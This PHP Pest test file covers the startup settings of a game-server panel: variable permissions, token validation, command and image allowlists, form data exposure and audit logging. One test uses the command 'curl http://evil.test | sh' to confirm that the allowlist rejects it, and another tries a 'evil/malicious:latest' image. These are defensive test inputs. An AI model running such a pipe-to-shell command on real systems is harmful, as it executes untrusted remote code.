<?php

use App\Enums\SubuserPermission;
use App\Filament\Server\Pages\Console;
use App\Filament\Server\Pages\Startup;
use App\Models\ActivityLog;
use App\Models\EggVariable;
use App\Models\ServerVariable;
use Filament\Facades\Filament;
use Illuminate\Support\Facades\Http;

use function Pest\Livewire\livewire;

beforeEach(fn () => Filament::setCurrentPanel('server'));
afterEach(fn () => Filament::setCurrentPanel(null));

it('forbids updating a startup variable that belongs to another server', function () {
    [$user, $server] = generateTestAccount();
    $foreign = createServerModel();
    $foreign->ensureVariablesExist();

    /** @var ServerVariable $foreignVariable */
    $foreignVariable = $foreign->serverVariables()->firstOrFail();
    $foreignVariable->update(['variable_value' => 'secret-value']);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $foreignVariable->id)
        ->assertForbidden();

    expect($foreignVariable->refresh()->variable_value)->toBe('secret-value');
});

it('forbids updating a startup variable the user cannot view', function () {
    [$user, $server] = generateTestAccount();
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => false, 'user_editable' => true]);
    $variable->update(['variable_value' => 'hidden']);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertForbidden();

    expect($variable->refresh()->variable_value)->toBe('hidden');
});

it('updates a startup variable on the tenant server', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string']]);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('changed');
});

it('validates the gsl token as the string that is stored', function (mixed $value, array $rules) {
    Http::fake();

    [$user, $server] = generateTestAccount([SubuserPermission::StartupUpdate, SubuserPermission::ControlRestart]);
    $server->egg->forceFill(['features' => ['gsl_token']])->saveOrFail();
    $variable = EggVariable::factory()->create(['egg_id' => $server->egg_id, 'env_variable' => 'STEAM_ACC', 'default_value' => '10', 'rules' => $rules, 'user_viewable' => true, 'user_editable' => true]);
    $server->ensureVariablesExist();

    $this->actingAs($user);
    Filament::setTenant($server);

    // The form state belongs to the client, which can set it to any type.
    livewire(Console::class)
        ->callAction('gsl_token', ['gsltoken' => $value])
        ->assertHasFormErrors(['gsltoken' => 'string']);

    expect($server->serverVariables()->where('variable_id', $variable->id)->value('variable_value'))->toBe('10');
})->with([
    'a boolean' => [false, ['required', 'not_in:0']],
    'a list' => [[str_repeat('x', 30)], ['required', 'max:20']],
]);

it('validates a blank gsl token against the egg rules', function (array $rules, string $value, string $expected) {
    Http::fake();

    [$user, $server] = generateTestAccount([SubuserPermission::StartupUpdate, SubuserPermission::ControlRestart]);
    $server->egg->forceFill(['features' => ['gsl_token']])->saveOrFail();
    $variable = EggVariable::factory()->create(['egg_id' => $server->egg_id, 'env_variable' => 'STEAM_ACC', 'default_value' => str_repeat('a', 32), 'rules' => $rules, 'user_viewable' => true, 'user_editable' => true]);
    $server->ensureVariablesExist();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Console::class)->callAction('gsl_token', ['gsltoken' => $value]);

    expect($server->serverVariables()->where('variable_id', $variable->id)->value('variable_value'))->toBe($expected);
})->with([
    'empty, required' => [['required', 'size:32'], '', str_repeat('a', 32)],
    'line breaks, required' => [['required', 'size:32'], "\n\n", str_repeat('a', 32)],
    'line breaks, string' => [['string', 'size:32'], "\n\n", str_repeat('a', 32)],
    'line breaks, nullable' => [['nullable', 'string', 'size:32'], "\n\n", ''],
]);

it('validates a blank startup variable value against the egg rules', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string', 'in:alpha,beta', 'max:5']]);
    $variable->update(['variable_value' => 'alpha']);

    $this->actingAs($user);
    Filament::setTenant($server);

    // Livewire requests are not trimmed, and the validator skips "in" and "max" for whitespace-only strings.
    livewire(Startup::class)
        ->call('update', str_repeat("\n", 10), $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('alpha');

    $variable->variable->update(['rules' => ['nullable', 'string', 'in:alpha,beta', 'max:5']]);

    livewire(Startup::class)
        ->call('update', str_repeat("\n", 10), $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('');

    // Saving a blank value again changes nothing, so nothing is logged.
    ActivityLog::query()->delete();

    livewire(Startup::class)
        ->call('update', '', $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('')
        ->and(ActivityLog::query()->where('event', 'server:startup.edit')->exists())->toBeFalse();
});

it('allows selecting a startup command inside the egg allowlist', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->egg->forceFill(['startup_commands' => ['java -jar test.jar', 'java -jar other.jar']])->saveOrFail();
    $server->forceFill(['startup' => 'java -jar test.jar'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.startup_select', 'java -jar other.jar')
        ->assertSuccessful();

    expect($server->refresh()->startup)->toBe('java -jar other.jar');
});

it('rejects a startup command outside the egg allowlist', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->egg->forceFill(['startup_commands' => ['java -jar test.jar']])->saveOrFail();
    $server->forceFill(['startup' => 'java -jar test.jar'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.startup_select', 'curl http://evil.test | sh')
        ->assertStatus(422);

    expect($server->refresh()->startup)->toBe('java -jar test.jar');
});

it('rejects a docker image outside the egg allowlist', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupDockerImage]);
    $server->egg->forceFill(['docker_images' => ['ghcr.io/pelican-eggs/yolks:java_21']])->saveOrFail();
    $server->forceFill(['image' => 'ghcr.io/pelican-eggs/yolks:java_21'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.image', 'evil/malicious:latest')
        ->assertStatus(422);

    expect($server->refresh()->image)->toBe('ghcr.io/pelican-eggs/yolks:java_21');
});

it('only fills the startup form with the server attributes it shows', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead]);
    $server->forceFill([
        'external_id' => 'billing-1234',
        'docker_labels' => ['proxy.auth' => 'user:hash'],
    ])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    $page = livewire(Startup::class)
        ->assertSuccessful()
        ->assertSchemaStateSet([
            'image' => $server->image,
            'startup' => $server->startup,
        ]);

    // The whole form state is sent to the browser, so nothing but the fields of the form may be in it.
    expect($page->get('data'))
        ->not->toHaveKeys(['external_id', 'docker_labels', 'owner_id', 'node_id', 'allocation_id', 'egg_id'])
        ->and(json_encode($page->get('data')))
        ->not->toContain('billing-1234')
        ->not->toContain('user:hash');
});

it('shows the stored value again when a new startup variable value is refused', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['required', 'string']]);
    $variable->update(['variable_value' => 'alpha']);

    $this->actingAs($user);
    Filament::setTenant($server);

    $path = "data.server_variables.record-$variable->id.variable_value";

    livewire(Startup::class)
        ->assertSet($path, 'alpha')
        ->set($path, '')
        ->assertNotified(trans('server/startup.validation_fail', ['variable' => $variable->variable->name]))
        ->assertSet($path, 'alpha');

    expect($variable->refresh()->variable_value)->toBe('alpha');
});

it('does not keep a startup variable change when its activity cannot be logged', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string']]);
    $original = $variable->variable_value;

    ActivityLog::creating(fn () => throw new RuntimeException('activity log unavailable'));

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertNotified(trans('server/startup.fail', ['variable' => $variable->variable->name]));

    expect($variable->refresh()->variable_value)->toBe($original);
});

it('splits a grouped variable name into its group and short name', function () {
    $variable = new EggVariable(['name' => 'World · Day Type']);
    expect($variable->groupName())->toBe('World')
        ->and($variable->shortName())->toBe('Day Type');

    $plain = new EggVariable(['name' => 'Server Name']);
    expect($plain->groupName())->toBeNull()
        ->and($plain->shortName())->toBe('Server Name');
});

it('shows one section per group, labels without the group, and saves a setting in a closed group', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->egg->variables()->delete();
    $make = fn (string $name, string $env, int $sort) => $server->egg->variables()->create([
        'name' => $name, 'description' => '', 'env_variable' => $env, 'default_value' => 'x',
        'user_viewable' => true, 'user_editable' => true, 'rules' => ['string'], 'sort' => $sort,
    ]);
    $make('Basics · Server Name', 'T_NAME', 1);
    $make('World · Day Type', 'T_DAY', 80);
    $make('Basics · Password', 'T_PASS', 2);
    $server->refresh()->ensureVariablesExist();

    $this->actingAs($user);
    Filament::setTenant($server);

    $html = livewire(Startup::class)->assertSuccessful()->html();
    expect($html)->toContain('Basics')->toContain('World')->toContain('Day Type')
        ->not->toContain('World · Day Type')
        ->and(strpos($html, 'Password'))->toBeLessThan(strpos($html, 'Day Type'));

    /** @var ServerVariable $day */
    $day = $server->serverVariables()->whereHas('variable', fn ($q) => $q->where('env_variable', 'T_DAY'))->firstOrFail();
    livewire(Startup::class)->call('update', 'onlynight', $day->id)->assertSuccessful();

    expect($day->refresh()->variable_value)->toBe('onlynight');
});

it('keeps the single Variables section for an egg without groups', function () {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead]);
    $server->ensureVariablesExist();
    $server->egg->variables()->update(['user_viewable' => true]);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)->assertSuccessful()->assertSee(trans('server/startup.variables'))->assertDontSee('server_variables_0');
});
